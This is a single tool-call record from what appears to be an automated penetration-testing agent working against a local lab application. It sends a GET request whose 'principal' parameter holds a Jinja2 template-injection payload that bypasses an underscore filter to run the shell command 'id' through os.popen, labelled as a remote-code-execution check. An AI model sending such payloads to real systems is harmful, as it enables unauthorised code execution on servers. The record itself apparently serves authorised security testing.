# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw6XWA.-pXM_J7ojnEk0vZ0YmxM4Ok5UlI"},"max-body-size":300,"max-requests":10,"method":"GET","query":{"payment":"100","principal":"{{params(p)}}","term":"60"},"timeout":15,"url":"http://127.0.0.1:32971/total_loan_payments","variables":{"p":["{% if lipsum|attr(\"%c%cglobals%c%c\"%(95,95,95,95))|attr(\"get\")(\"os\")|attr(\"popen\")(\"id\")|attr(\"read\")() %}1{% else %}2{% endif %}","{% if cycler %}1{% else %}2{% endif %}"]}},"identifier":"rce_check_underscore_bypass"}
```

